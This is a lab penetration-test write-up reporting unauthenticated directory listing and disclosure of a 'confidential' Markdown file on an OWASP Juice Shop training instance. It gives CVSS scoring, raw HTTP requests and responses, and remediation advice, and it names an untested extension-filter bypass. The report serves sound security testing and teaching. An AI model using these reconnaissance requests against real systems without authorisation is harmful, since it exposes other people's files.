# Unauthenticated Directory Listing and Confidential Document Disclosure via `/ftp`

## Summary
The OWASP Juice Shop instance exposes an unauthenticated directory listing at `GET /ftp`, revealing the names, sizes, and modification dates of ten files/directories that are not linked from the application's normal UI — including a KeePass credential database (`incident-support.kdbx`), an "encrypted announcement," and backup files (`.bak`). A file-extension filter restricts direct download to `.md`/`.pdf` files only (confirmed — other extensions return `403`), but at least one of the downloadable `.md` files is itself marked confidential in its own content and was retrieved in full without any authentication. This was first identified via `ffuf` during initial recon and independently reproduced through Burp Suite (`send_http1_request`) in this session.

## Severity

**CVSS 3.1 Vector:** `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:L/I:N/A:N`
**Base Score:** 5.3 (Medium)

**Metric rationale** — based strictly on the three Burp-captured exchanges below, not on the theoretical worst case for this bug class:
- **Attack Vector (AV): Network** — all three requests were made over plain HTTP to the app's listening port; no local/adjacent access needed.
- **Attack Complexity (AC): Low** — each request is a single, unmodified `GET` with no timing, race, or environmental conditions required.
- **Privileges Required (PR): None** — no `Authorization` header, cookie, or session was sent or needed on any of the three requests; all three succeeded (or were filtered) purely on the basis of the URL path.
- **User Interaction (UI): None** — the attacker issues the requests directly; no victim action is involved.
- **Scope (S): Unchanged** — the disclosure stays within the vulnerable component's own authorization boundary (the file-serving route); no evidence of an escape into a different security authority was observed.
- **Confidentiality (C): Low** — evidence supports disclosure of one document explicitly marked confidential (`acquisitions.md`, see reproduction step 3) plus the existence/filenames/sizes of several other sensitive-sounding files via the directory listing (step 1). This is a real but bounded disclosure: the extension filter (step 2, confirmed `403`) blocked direct retrieval of the higher-value `.kdbx`/`.bak` files in this test, so I scored Low rather than High. Re-fetching and fully reading `acquisitions.md` (909 bytes, `GET /ftp/acquisitions.md` via the same Burp/tunnel path) confirms the "confidential" framing is a label only — the body is Lorem Ipsum placeholder text (no acquisition targets, financial figures, credentials, hostnames, or PII), so this does not push Confidentiality higher on its own. Confidentiality scored as Low after reviewing the actual content of the retrieved document (not just the file listing). **Not included in this score:** OWASP Juice Shop has a documented "poison null byte" technique for bypassing this exact extension filter; I did not attempt or confirm it in this session, so I am not scoring for it. If that bypass is separately confirmed to retrieve `incident-support.kdbx` or the `.bak` files, Confidentiality should be re-scored (likely High) and this document revised.
- **Integrity (I): None** — all three requests were `GET`s; no evidence of any write/modify capability was tested or observed.
- **Availability (A): None** — no availability impact was tested or observed.

## Affected Endpoint(s)
- `GET /ftp` — directory listing
- `GET /ftp/{filename}` — individual file retrieval (filtered to `.md`/`.pdf` by `fileServer.js`)

Target: OWASP Juice Shop, Docker container `juice-shop` on host `192.168.100.11` (kali), app listening on port `3000`. Requests in this write-up were issued from Burp Suite through an SSH local port-forward (`ssh -L 13000:127.0.0.1:3000 kali`) to `127.0.0.1:13000`, because Burp's own process could not otherwise route to the kali LAN IP (`192.168.100.11:3000`) in this environment — the vulnerability itself is on the app, not the tunnel; the tunnel was only needed to get a working Burp-to-target path.

## Reproduction Steps

**1. Unauthenticated directory listing**
```
GET /ftp HTTP/1.1
Host: 127.0.0.1:13000
Accept: text/html
Connection: close

```
```
HTTP/1.1 200 OK
Access-Control-Allow-Origin: *
X-Content-Type-Options: nosniff
X-Frame-Options: SAMEORIGIN
Feature-Policy: payment 'self'
X-Recruiting: /#/jobs
Content-Type: text/html; charset=utf-8
Content-Length: 11319
...
<title>listing directory /ftp</title>
...
<li><a href="ftp/quarantine" ...>quarantine</a></li>
<li><a href="ftp/acquisitions.md" ...><span class="size">909</span>...</a></li>
<li><a href="ftp/announcement_encrypted.md" ...><span class="size">369237</span>...</a></li>
<li><a href="ftp/coupons_2013.md.bak" ...><span class="size">131</span>...</a></li>
<li><a href="ftp/eastere.gg" ...><span class="size">324</span>...</a></li>
<li><a href="ftp/encrypt.pyc" ...><span class="size">573</span>...</a></li>
<li><a href="ftp/incident-support.kdbx" ...><span class="size">3246</span>...</a></li>
<li><a href="ftp/legal.md" ...><span class="size">3047</span>...</a></li>
<li><a href="ftp/package-lock.json.bak" ...><span class="size">750353</span>...</a></li>
<li><a href="ftp/package.json.bak" ...><span class="size">4263</span>...</a></li>
<li><a href="ftp/suspicious_errors.yml" ...><span class="size">723</span>...</a></li>
```
*(directory-listing boilerplate CSS/JS omitted from this excerpt — full response body captured is 11,319 bytes)*

**2. File-extension filter confirmed on non-`.md`/`.pdf` files**
```
GET /ftp/package.json.bak HTTP/1.1
Host: 127.0.0.1:13000
Accept: */*
Connection: close

```
```
HTTP/1.1 403 Forbidden
Access-Control-Allow-Origin: *
X-Content-Type-Options: nosniff
X-Frame-Options: SAMEORIGIN
Feature-Policy: payment 'self'
X-Recruiting: /#/jobs
Content-Type: text/html; charset=utf-8
Content-Length: 1934
...
<title>Error: Only .md and .pdf files are allowed!</title>
...
<h2><em>403</em> Error: Only .md and .pdf files are allowed!</h2>
<ul id="stacktrace"><li> &nbsp; &nbsp;at verify (/juice-shop/build/routes/fileServer.js:68:18)</li>...
```
This confirms `incident-support.kdbx`, `package-lock.json.bak`, `package.json.bak`, `coupons_2013.md.bak`, and `encrypt.pyc` were **not** retrievable via this direct route in this test — only their existence, name, size, and last-modified date were disclosed by step 1.

**3. Confirmed retrieval of a confidential document (`.md`, unfiltered)**
```
GET /ftp/acquisitions.md HTTP/1.1
Host: 127.0.0.1:13000
Accept: */*
Connection: close

```
```
HTTP/1.1 200 OK
Access-Control-Allow-Origin: *
X-Content-Type-Options: nosniff
X-Frame-Options: SAMEORIGIN
Feature-Policy: payment 'self'
X-Recruiting: /#/jobs
Accept-Ranges: bytes
Cache-Control: public, max-age=0
Last-Modified: Tue, 11 Aug 2026 05:21:02 GMT
ETag: W/"38d-19fef445a30"
Content-Type: text/markdown; charset=UTF-8
Content-Length: 909
Vary: Accept-Encoding
Date: Sun, 20 Sep 2026 18:10:25 GMT
Connection: close

# Planned Acquisitions

> This document is confidential! Do not distribute!

Our company plans to acquire several competitors within the next year.
This will have a significant stock market impact as we will elaborate in
detail in the following paragraph:
...
Our shareholders will be excited. It's true. No fake news.
```
The document's own first line of content is `> This document is confidential! Do not distribute!` — retrieved with zero authentication.

## Impact
Based strictly on the evidence above, an unauthenticated attacker can:
- Enumerate the existence, exact filename, size, and last-modified timestamp of 10 files/directories under `/ftp` that are not linked anywhere in the normal application UI (step 1) — including a KeePass database (`incident-support.kdbx`) and what appear to be source-control/dependency backups (`package.json.bak`, `package-lock.json.bak`), signaling their presence to an attacker even though direct download of those specific files was blocked in this test (step 2).
- Download and read the full contents of any `.md`/`.pdf` file under `/ftp`, including at least one document the application itself labels confidential (`acquisitions.md`, step 3) — a genuine, demonstrated confidentiality breach, not merely a filename leak.

This write-up does **not** claim that the `.kdbx`/`.bak` files are downloadable or crackable, that a null-byte or other filter bypass exists, or that any credentials were recovered — none of that was tested in this session.

## Remediation
- Disable directory listing on `/ftp` (this app uses Express's `serve-index` per the stack trace in step 2 — remove or replace with a route that serves only explicitly intended files).
- Remove non-production artifacts (`.bak` files, `incident-support.kdbx`, `encrypt.pyc`, `suspicious_errors.yml`) from any path reachable by the web server entirely, rather than relying on an extension allowlist to gate access to them — the files should not be deployed to a public-facing directory at all.
- If any file under `/ftp` is intended to be publicly served, require authentication and confirm the requesting user has a legitimate business reason to access it; the `acquisitions.md` content itself states it should not be distributed, contradicting its current unauthenticated availability.

## References
- CWE-548: Exposure of Information Through Directory Listing
- CWE-200: Exposure of Sensitive Information to an Unauthorized Actor
- OWASP: [Testing for Directory Listing/Indexing (WSTG-CONF-04)](https://owasp.org/www-project-web-security-testing-guide/)
- `methodology/juice-shop-recon.md` — original ffuf discovery of `/ftp`
- `methodology/juice-shop-hypotheses.md` — hypothesis backlog this finding was pulled from (noted there as a chained-challenge candidate, not originally hypothesis #1)
